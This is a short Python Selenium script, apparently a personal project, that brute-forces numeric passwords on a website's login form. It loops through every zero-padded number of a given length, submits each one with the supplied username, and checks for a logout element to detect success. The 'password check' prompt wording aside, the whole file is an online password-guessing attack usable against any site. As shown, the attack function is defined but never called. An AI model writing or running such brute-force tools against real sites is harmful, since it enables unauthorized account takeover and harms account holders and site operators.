from selenium import webdriver
import time
from selenium.webdriver.common.by import By
from selenium.common.exceptions import NoSuchElementException
web = input("copy the website you want to password check ")
username = input("copy your username ")
n = int(input("how long is the password"))

max_val = 10**n
driver = webdriver.Chrome()
driver.get(web)

def numbers_only():
    for i in range(max_val):
        password = str(i).zfill(n)
        try:
            user_box = driver.find_element(By.NAME, "username")
            pass_box = driver.find_element(By.NAME, "password")
        except NoSuchElementException:
            continue
        user_box.clear()
        pass_box.clear()
        user_box.send_keys(username)
        pass_box.send_keys(password)
        pass_box.submit()

        time.sleep(5)
        try:
            driver.find_element(By.ID, "logout")
            print("Logged in!")
            break
        except NoSuchElementException:
            continue


